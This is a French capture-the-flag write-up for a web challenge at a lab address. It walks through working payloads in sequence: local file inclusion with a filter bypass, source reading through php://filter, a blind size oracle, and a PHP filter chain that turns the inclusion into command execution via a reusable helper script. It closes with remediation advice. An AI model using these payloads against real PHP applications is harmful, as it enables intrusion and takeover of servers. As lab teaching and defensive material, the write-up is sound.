# Marvel vs DC

- **Catégorie :** Injection
- **Difficulté :** medium
- **Cible :** `10.10.0.39:80`
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{...}` (à récupérer via l'étape 7)

---

## Résumé de la chaîne d'exploitation

```
Reconnaissance de la page d'accueil (?view=dc / ?view=marvel)
  └─> Identification d'un pattern d'inclusion PHP dynamique (include $_GET['view'] . $ext)
        └─> Confirmation de la LFI via ?view=dc/../../../../etc/passwd&extension=
              └─> Lecture du code source d'index.php via php://filter/convert.base64-encode
                    └─> Analyse du filtre : containsStr($_GET['view'], 'dc'|'marvel') requis
                          └─> Détection de la SIZE de baseline (478) pour discriminer succès/échec
                                └─> Escalade LFI → RCE via PHP Filter Chain (Synacktiv)
                                      └─> Énumération du filesystem en tant que www-data
                                            └─> Découverte de "unguessable_user_dot_txt_file.txt" (mode 000, owner www-data)
                                                  └─> chmod 644 par l'owner + lecture du fichier
                                                        └─> Flag  🏁
```

---

## Techniques utilisées

- Reconnaissance manuelle du HTML pour identifier un paramètre GET suspicieux (`?view=`)
- Test de Local File Inclusion (LFI) avec traversée de répertoires et neutralisation du suffixe `.php` via un second paramètre
- Contournement d'un filtre naïf (`strpos`) en glissant la sous-chaîne autorisée dans le path traversal
- Lecture de code source distant via le wrapper `php://filter/convert.base64-encode/resource=…`
- Discrimination d'existence de fichiers via la taille de la réponse HTTP (technique aveugle)
- Escalade LFI → RCE via **PHP Filter Chain Oracle** (chaîne d'encodages `iconv` + `base64` qui synthétise du code PHP à partir d'un flux vide)
- Abus des permissions Linux : `chmod` est un privilège du **owner**, indépendant du mode courant du fichier (même `----------`)

## Outils utilisés

`curl`, `bash`, `perl` (extraction multiline), `python3`, `git`,
[`php_filter_chain_generator`](https://github.com/synacktiv/php_filter_chain_generator) (Synacktiv)

---

## 1. Reconnaissance — analyse de la page d'accueil

```bash
curl -s "http://10.10.0.39/" | grep -oE '(src|href)="[^"]*"'
```

```
href="/style.css"
href="/?view=dc"
href="/?view=marvel"
```

**Analyse :** deux liens utilisent un paramètre `view=` qui suggère un pattern classique d'inclusion PHP dynamique du type `include($_GET['view'] . '.php')`. C'est un indicateur fort de LFI (Local File Inclusion).

Les fichiers `dc.php` et `marvel.php` existent directement (retour 200), mais leur contenu est purement décoratif (une image aléatoire) — ils ne sont pas la vraie cible.

---

## 2. Confirmation de la LFI

Test avec traversée de répertoires vers `/etc/passwd`, tout en conservant `dc` dans la valeur (pour un éventuel filtre) et en neutralisant le suffixe `.php` par un paramètre `extension=` vide :

```bash
curl -s "http://10.10.0.39/?view=dc/../../../../etc/passwd&extension="
```

```
Here you go!root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
```

**LFI confirmée**. Aucun utilisateur non-système n'apparaît dans `/etc/passwd` — c'est un container Docker (confirmé plus tard via `/proc/mounts`).

---

## 3. Lecture du code source de l'application

Utilisation du wrapper `php://filter` pour récupérer le code PHP en base64 sans qu'il ne soit exécuté :

```bash
curl -s "http://10.10.0.39/?view=php://filter/convert.base64-encode/resource=dc/../../../../var/www/html/index.php&extension=" \
  | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d
```

Extrait pertinent :

```php
$ext = isset($_GET["extension"]) ? $_GET["extension"] : '.php';
if(isset($_GET['view'])) {
    if(containsStr($_GET['view'], 'dc') || containsStr($_GET['view'], 'marvel')) {
        echo 'Here you go!';
        include $_GET['view'] . $ext;
    }
}
```

**Analyse du filtre :**
- `containsStr` utilise `strpos` — vérifie juste la présence de la sous-chaîne "dc" OU "marvel" dans `$_GET['view']`, n'importe où.
- Notre payload `dc/../../../../etc/passwd` passe le filtre trivialement.
- `extension=` (vide) supprime le suffixe `.php` par défaut, permettant d'inclure des fichiers sans extension.

---

## 4. Discrimination d'existence via la taille de réponse

Comme le include échoue silencieusement quand le fichier n'existe pas / n'est pas lisible, on utilise la taille du body HTTP comme oracle :

```bash
curl -s -o /dev/null -w "SIZE:%{size_download}\n" \
  "http://10.10.0.39/?view=dc/../../../../etc/passwd&extension="
# → SIZE:1317   (contenu inclus)

curl -s -o /dev/null -w "SIZE:%{size_download}\n" \
  "http://10.10.0.39/?view=dc/../../../../etc/fichier_bidon&extension="
# → SIZE:478    (baseline HTML uniquement)
```

**Baseline : 478 = miss. Toute réponse > 478 indique que le fichier existe et est lisible par `www-data`.** Ce baseline sera utilisé ensuite pour fuzzer aveuglément l'existence de `user.txt`.

Aucun chemin standard (`/user.txt`, `/root/user.txt`, `/var/www/html/user.txt`, `/home/*/user.txt`, `/app/user.txt`, `/flag.txt`, etc.) ne retourne un HIT. Le fichier est donc caché, avec un nom non-standard, ou dans un chemin non-standard → il faut lister le filesystem, ce qui implique une **RCE**.

---

## 5. Escalade LFI → RCE via PHP Filter Chain

Techniques essayées avant d'arriver à la bonne :
- ❌ `data://text/plain;base64,…` — bloqué (`allow_url_include=Off`)
- ❌ `pearcmd.php` — absent (`SIZE:478` sur `/usr/share/php/pearcmd.php`)
- ❌ Session poisoning — l'app n'appelle jamais `session_start()`
- ❌ Log poisoning — logs Apache non lisibles
- ✅ **PHP Filter Chain Oracle** — fonctionne uniquement avec `include()` + `php://filter`, sans besoin d'`allow_url_include`

Cette technique (publiée par Synacktiv) synthétise du code PHP arbitraire à partir d'un flux vide (`php://temp`) par une longue succession de conversions `iconv` et `base64` qui exploitent le comportement de certaines transformations pour produire des octets contrôlés.

```bash
# Installation
git clone https://github.com/synacktiv/php_filter_chain_generator.git /tmp/php_filter_chain_generator
```

```bash
# Génération d'une chaîne qui produit <?=system($_GET[0]);?>
CHAIN=$(python3 /tmp/php_filter_chain_generator/php_filter_chain_generator.py \
  --chain '<?=system($_GET[0]);?>' 2>&1 | grep -oE 'php://filter[^ ]*')
```

**Adaptation au filtre "dc" :** la chaîne générée se termine par `resource=php://temp`, qui ne contient pas la sous-chaîne "dc". On remplace donc par un fichier valide contenant "dc" dans son path, par exemple `/var/www/html/dc.php` (existe, lisible, petit) :

```bash
CHAIN_DC="${CHAIN/resource=php:\/\/temp/resource=\/var\/www\/html\/dc.php}"
```

**Exécution d'une commande :**

```bash
curl -s -G "http://10.10.0.39/" \
  --data-urlencode "view=${CHAIN_DC}" \
  --data-urlencode "extension=" \
  --data-urlencode "0=id"
```

```
Here you go!uid=33(www-data) gid=33(www-data) groups=33(www-data),4(adm)
```

🎉 **RCE obtenue en tant que `www-data`.**

---

## 6. Énumération du filesystem et découverte du fichier

Helper pour exécuter des commandes et extraire la sortie multiline proprement :

```bash
cat > /tmp/run.sh << 'BASH_EOF'
#!/bin/bash
CHAIN=$(python3 /tmp/php_filter_chain_generator/php_filter_chain_generator.py \
  --chain '<?=system($_GET[0]);?>' 2>&1 | grep -oE 'php://filter[^ ]*')
CHAIN_DC="${CHAIN/resource=php:\/\/temp/resource=\/var\/www\/html\/dc.php}"

curl -s -G "http://10.10.0.39/" \
  --data-urlencode "view=${CHAIN_DC}" \
  --data-urlencode "extension=" \
  --data-urlencode "0=$1" \
| perl -0777 -ne 'if(/Here you go!(.*?)\s*<\/div>/s){print $1}'
BASH_EOF
chmod +x /tmp/run.sh
```

**Listing du webroot :**

```bash
bash /tmp/run.sh "ls -la /var/www/html/"
```

```
total 60
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 .
drwxr-xr-x 1 root     root     4096 Aug 27 11:43 ..
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 dc
-rw-r--r-- 1 www-data www-data   48 Jul 23 13:42 dc.php
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 fonts
-rw-r--r-- 1 www-data www-data 1027 Jul 23 13:42 index.php
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 marvel
-rw-r--r-- 1 www-data www-data   52 Jul 23 13:42 marvel.php
-rw-r--r-- 1 www-data www-data 1461 Jul 23 13:42 style.css
---------- 1 www-data www-data   52 Jul 23 13:42 unguessable_user_dot_txt_file.txt
```

**Analyse :**
- Le fichier cible s'appelle **`unguessable_user_dot_txt_file.txt`** — délibérément choisi pour être introuvable par fuzzing sur des wordlists standards.
- Les permissions sont `----------` (mode **000**) : aucune permission en lecture pour personne, y compris le propriétaire `www-data`.
- **Mais** : sous Linux, l'appel système `chmod()` est autorisé pour le propriétaire du fichier (ou root), **indépendamment du mode courant**. Comme on est `www-data` et que le fichier appartient à `www-data`, on peut le rendre lisible.

---

## 7. Récupération du flag

```bash
bash /tmp/run.sh "chmod 644 /var/www/html/unguessable_user_dot_txt_file.txt && cat /var/www/html/unguessable_user_dot_txt_file.txt"
```

```
EPI{...}
```

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Include dynamique basé sur un paramètre utilisateur** : ne jamais faire `include($_GET[...])` même avec un filtre. Utiliser une whitelist stricte (`switch($_GET['view']) { case 'dc': include 'dc.php'; break; ... }`) plutôt qu'un `strpos` naïf qui laisse passer n'importe quel chemin contenant la sous-chaîne.
- **Filtre `strpos` insuffisant** : `containsStr($view, 'dc')` autorise trivialement `dc/../../../etc/passwd`, `php://filter/…/resource=…dc…`, `data://text/dc,…`, etc. Un filtre "contient" ne vaut rien contre un attaquant qui contrôle la chaîne.
- **`extension` en paramètre GET** : concaténer un suffixe utilisateur au chemin d'include est doublement dangereux — l'attaquant peut vider le suffixe pour inclure n'importe quel fichier, ou l'utiliser pour cibler un type spécifique.
- **Wrapper `php://filter` non désactivé** : la directive PHP `disable_functions` ne suffit pas ; il faut aussi restreindre les stream wrappers via `open_basedir` et bannir l'utilisation des wrappers `php://filter`, `data://`, `expect://`, `phar://` dans les includes.
- **Propriétaire des fichiers sensibles = utilisateur web** : `user.txt` (ou tout autre secret) ne doit **jamais** appartenir à l'utilisateur qui fait tourner PHP. Le mode `000` donne une fausse impression de sécurité — le propriétaire peut toujours faire `chmod` pour rouvrir les permissions. Le secret doit appartenir à un autre utilisateur (ex. `root`) et être lisible via un mécanisme contrôlé (SUID binary, endpoint authentifié, etc.).
- **Principe de moindre privilège** : l'utilisateur `www-data` ne devrait avoir aucun accès en lecture aux répertoires contenant des flags/secrets, ni aucun droit `chmod` dessus (fichier propriétaire = un autre user).
- **Baseline de réponse constante** : renvoyer strictement le même contenu HTTP (taille, headers) que le fichier soit inclus ou non, pour empêcher les attaques par oracle de taille comme celle utilisée en étape 4.
